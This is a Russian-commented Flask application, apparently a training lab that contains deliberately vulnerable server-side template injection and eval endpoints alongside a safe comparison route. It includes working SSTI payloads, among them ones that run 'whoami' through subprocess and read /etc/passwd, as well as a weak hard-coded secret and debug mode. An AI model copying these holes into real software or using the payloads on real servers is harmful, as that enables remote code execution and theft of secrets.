from flask import Flask, request, render_template_string, render_template
import os

app = Flask(__name__)
app.secret_key = 'vulnerable_secret_key_12345'  # Уязвимость: слабый секрет

# Уязвимость 1: SSTI через render_template_string (самая опасная)
@app.route('/ssti1')
def ssti_vulnerable():
    """
    Уязвимость: пользовательский ввод напрямую передается в render_template_string
    Это позволяет выполнить произвольный код на сервере
    """
    name = request.args.get('name', 'Guest')
    
    # ОПАСНО! Прямая конкатенация строки с пользовательским вводом
    template = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>SSTI Demo</title>
        <style>
            body {{ font-family: Arial; margin: 40px; background: #f0f0f0; }}
            .result {{ background: white; padding: 20px; border-radius: 5px; box-shadow: 0 2px 5px rgba(0,0,0,0.1); }}
            pre {{ background: #f4f4f4; padding: 10px; overflow-x: auto; }}
            .warning {{ color: red; font-weight: bold; }}
        </style>
    </head>
    <body>
        <h1>SSTI Vulnerability Demo</h1>
        <div class="result">
            <h2>Hello, {name}!</h2>
            <p class="warning">⚠️ This page is vulnerable to SSTI (Server-Side Template Injection)</p>
            <p>Try injecting template code in the 'name' parameter:</p>
            <pre>?name={{ config }}</pre>
            <pre>?name={{ self.__class__.__mro__[1].__subclasses__() }}</pre>
            <pre>?name={{ ''.__class__.__mro__[1].__subclasses__()[400]('whoami').read() }}</pre>
            <hr>
            <h3>Current output:</h3>
            <div style="background: #e8f4fd; padding: 10px; border-radius: 3px;">
                {name}
            </div>
        </div>
        <p><a href="/">Back to home</a></p>
    </body>
    </html>
    """
    
    return render_template_string(template)


# Уязвимость 2: SSTI через render_template с динамическим шаблоном
@app.route('/ssti2')
def ssti_vulnerable2():
    """
    Уязвимость: имя шаблона формируется из пользовательского ввода
    Злоумышленник может подставить имя файла и прочитать другие шаблоны
    """
    template_name = request.args.get('template', 'index.html')
    
    # ОПАСНО! Пользователь может указать любой шаблон
    try:
        return render_template(template_name)
    except Exception as e:
        return render_template('error.html', error=str(e))


# Уязвимость 3: SSTI через eval в контексте шаблона
@app.route('/ssti3')
def ssti_vulnerable3():
    """
    Уязвимость: передача опасных функций в контекст шаблона
    """
    expression = request.args.get('expr', '2 + 2')
    
    # ОПАСНО! eval может выполнить произвольный код
    try:
        result = eval(expression)
    except:
        result = "Error evaluating expression"
    
    template = f"""
    <!DOCTYPE html>
    <html>
    <head><title>SSTI with eval</title></head>
    <body>
        <h1>Expression Evaluator (Vulnerable)</h1>
        <p>Expression: {expression}</p>
        <p>Result: {result}</p>
        <p>Try: ?expr=__import__('os').system('whoami')</p>
        <a href="/">Back</a>
    </body>
    </html>
    """
    
    return render_template_string(template)


# Уязвимость 4: SSTI через config (информационная утечка)
@app.route('/ssti4')
def ssti_vulnerable4():
    """
    Уязвимость: пользователь может прочитать конфигурацию приложения
    """
    query = request.args.get('q', '')
    
    template = f"""
    <!DOCTYPE html>
    <html>
    <head><title>Search (Vulnerable)</title></head>
    <body>
        <h1>Search</h1>
        <form method="GET">
            <input type="text" name="q" value="{query}" style="width: 300px;">
            <button type="submit">Search</button>
        </form>
        <div>
            <h3>Results for: {query}</h3>
            <p>Try: {{ config }} to see application configuration</p>
            <p>Try: {{ config['SECRET_KEY'] }} to get secret key</p>
        </div>
        <a href="/">Back</a>
    </body>
    </html>
    """
    
    return render_template_string(template)


# Безопасная версия (для сравнения)
@app.route('/safe')
def ssti_safe():
    """
    Безопасная версия: использование безопасного рендеринга
    """
    name = request.args.get('name', 'Guest')
    
    # БЕЗОПАСНО! Flask autoescape включен по умолчанию для обычных шаблонов
    return render_template('index.html', name=name)


# Главная страница
@app.route('/')
def index():
    return render_template('index.html')


# Страница с примерами эксплуатации
@app.route('/exploits')
def exploits():
    exploits_data = {
        'basic': [
            {'payload': '{{ 7*7 }}', 'result': '49', 'description': 'Simple arithmetic - проверка наличия SSTI'},
            {'payload': '{{ config }}', 'result': 'Application config', 'description': 'Получение конфигурации приложения'},
            {'payload': '{{ self.__class__.__mro__ }}', 'result': 'MRO chain', 'description': 'Обход цепочки наследования'},
        ],
        'rce': [
            {'payload': '{{ self.__class__.__mro__[1].__subclasses__() }}', 'result': 'All classes', 'description': 'Получение всех доступных классов'},
            {'payload': '{{ self.__class__.__mro__[1].__subclasses__()[400] }}', 'result': 'subprocess.Popen', 'description': 'Доступ к subprocess (индекс может отличаться)'},
            {'payload': '{{ self.__class__.__mro__[1].__subclasses__()[400]("whoami", shell=True, stdout=-1).communicate() }}', 'result': 'Command execution', 'description': 'Выполнение команд ОС'},
        ],
        'advanced': [
            {'payload': '{{ request.application.__globals__.__builtins__.__import__("os").popen("cat /etc/passwd").read() }}', 'result': 'File read', 'description': 'Чтение файлов через request'},
            {'payload': '{{ config.__class__.__init__.__globals__["os"].popen("ls -la").read() }}', 'result': 'Directory listing', 'description': 'Доступ к os через config'},
        ]
    }
    
    return render_template('exploits.html', exploits=exploits_data)


if __name__ == '__main__':
    # Уязвимость: debug=True в продакшене
    app.run(host='0.0.0.0', port=5000, debug=True)